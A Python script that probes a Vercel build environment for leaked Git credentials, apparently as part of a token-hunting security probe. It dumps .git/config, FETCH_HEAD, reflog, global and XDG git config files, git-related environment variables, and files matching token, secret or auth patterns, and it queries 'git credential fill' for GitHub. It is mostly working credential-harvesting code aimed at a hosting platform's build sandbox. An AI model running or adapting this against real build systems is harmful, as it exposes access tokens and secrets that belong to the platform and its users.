import os, re, subprocess, json, glob

print("=" * 60)
print("GIT METADATA DEEP DIVE")
print("=" * 60)

# 1. Full .git/config — does it contain the clone URL with token?
print("\n--- .git/config ---")
for path in ['.git/config', '/vercel/path0/.git/config']:
    try:
        with open(path) as f:
            print(f"  [{path}]:")
            for line in f.read().split('\n'):
                print(f"    {line}")
    except:
        pass

# 2. Git remote -v (verbose, shows fetch/push URLs)
print("\n--- git remote -v ---")
r = subprocess.run(['git', 'remote', '-v'], capture_output=True, text=True)
print(f"  {r.stdout}")
print(f"  stderr: {r.stderr[:200]}")

# 3. Git log — full history with author emails
print("\n--- git log (all commits) ---")
r = subprocess.run(['git', 'log', '--all', '--format=%H|%an|%ae|%cn|%ce|%s', '--max-count=50'],
                    capture_output=True, text=True)
for line in r.stdout.strip().split('\n'):
    if line:
        print(f"  {line}")

# 4. Git reflog — shows ALL operations including token-authenticated ones
print("\n--- git reflog ---")
r = subprocess.run(['git', 'reflog', '--all', '--max-count=50'], capture_output=True, text=True)
for line in r.stdout.strip().split('\n'):
    if line:
        print(f"  {line}")

# 5. Git stash
print("\n--- git stash list ---")
r = subprocess.run(['git', 'stash', 'list'], capture_output=True, text=True)
print(f"  {r.stdout or 'empty'}")

# 6. Git notes
print("\n--- git notes ---")
r = subprocess.run(['git', 'notes', 'list'], capture_output=True, text=True)
print(f"  {r.stdout or 'empty'}")

# 7. All branches (local + remote)
print("\n--- git branch -a ---")
r = subprocess.run(['git', 'branch', '-a'], capture_output=True, text=True)
print(f"  {r.stdout}")

# 8. Git tags
print("\n--- git tag ---")
r = subprocess.run(['git', 'tag', '-l'], capture_output=True, text=True)
print(f"  {r.stdout or 'none'}")

# 9. Packed refs
print("\n--- .git/packed-refs ---")
try:
    with open('.git/packed-refs') as f:
        for line in f.read().split('\n')[:20]:
            print(f"  {line}")
except:
    print("  not found")

# 10. FETCH_HEAD — contains the URL used for fetch (may have token)
print("\n--- .git/FETCH_HEAD ---")
try:
    with open('.git/FETCH_HEAD') as f:
        print(f"  {f.read()[:500]}")
except:
    print("  not found")

# 11. Git credential cache/store
print("\n--- credential helpers ---")
r = subprocess.run(['git', 'config', '--list', '--show-origin'], capture_output=True, text=True)
for line in r.stdout.split('\n'):
    if 'credential' in line.lower() or 'helper' in line.lower() or 'url' in line.lower():
        print(f"  {line}")

# 12. ALL files in .git/ recursively — look for token files
print("\n--- .git/ directory tree ---")
for root, dirs, files in os.walk('.git'):
    depth = root.count(os.sep) - '.git'.count(os.sep)
    if depth > 3:
        dirs.clear()
        continue
    for f in files:
        full = os.path.join(root, f)
        size = os.path.getsize(full)
        print(f"  {full} ({size} bytes)")

# 13. Read interesting .git files for token leakage
print("\n--- Interesting .git files content ---")
interesting_files = [
    '.git/config',
    '.git/FETCH_HEAD',
    '.git/ORIG_HEAD',
    '.git/COMMIT_EDITMSG',
    '.git/description',
    '.git/info/exclude',
]
# Also check for credential files
for pattern in ['.git/credentials', '.git/*token*', '.git/*secret*', '.git/*auth*']:
    interesting_files.extend(glob.glob(pattern))

for path in interesting_files:
    try:
        with open(path) as f:
            content = f.read()
            if content.strip():
                print(f"\n  [{path}]:")
                print(f"    {content[:300]}")
    except:
        pass

# 14. Check if the clone is shallow or full
print("\n--- Clone depth ---")
if os.path.exists('.git/shallow'):
    with open('.git/shallow') as f:
        print(f"  SHALLOW clone: {f.read()[:200]}")
else:
    print("  Full clone (no .git/shallow)")
    # Count objects
    r = subprocess.run(['git', 'rev-list', '--all', '--count'], capture_output=True, text=True)
    print(f"  Total commits: {r.stdout.strip()}")

# 15. Git fsck — check for dangling objects (unreferenced commits/blobs)
print("\n--- git fsck (dangling objects) ---")
r = subprocess.run(['git', 'fsck', '--unreachable', '--no-reflogs'], capture_output=True, text=True, timeout=10)
for line in r.stdout.split('\n')[:20]:
    if line.strip():
        print(f"  {line}")
for line in r.stderr.split('\n')[:10]:
    if line.strip():
        print(f"  {line}")

# 16. Environment variables related to git
print("\n--- Git-related env vars ---")
for k, v in sorted(os.environ.items()):
    if 'git' in k.lower() or 'GIT' in k:
        print(f"  {k}={v[:200]}")

# 17. Check global git config
print("\n--- Global git config ---")
for path in ['/vercel/.gitconfig', '/root/.gitconfig', os.path.expanduser('~/.gitconfig')]:
    try:
        with open(path) as f:
            content = f.read()
            if content.strip():
                print(f"  [{path}]:")
                for line in content.split('\n'):
                    print(f"    {line}")
    except:
        pass

# 18. XDG git config
print("\n--- XDG git config ---")
for path in ['/vercel/.config/git/config', '/vercel/.config/git/credentials']:
    try:
        with open(path) as f:
            print(f"  [{path}]: {f.read()[:300]}")
    except:
        pass

# 19. Check if git-credential-store has cached the token
print("\n--- git credential reject test ---")
r = subprocess.run(
    ['git', 'credential', 'fill'],
    input='protocol=https\nhost=github.com\npath=shakedbiner/vercel-git-token-hunt.git\n\n',
    capture_output=True, text=True, timeout=5
)
print(f"  stdout: {r.stdout[:500]}")
print(f"  stderr: {r.stderr[:200]}")

# 20. Check the git index for any extra tracked files
print("\n--- git ls-files ---")
r = subprocess.run(['git', 'ls-files', '--others', '--ignored', '--exclude-standard'],
                    capture_output=True, text=True)
if r.stdout.strip():
    print(f"  Ignored/untracked: {r.stdout[:300]}")
else:
    print("  No extra files")

print("\n" + "=" * 60)
print("GIT METADATA SCAN COMPLETE")
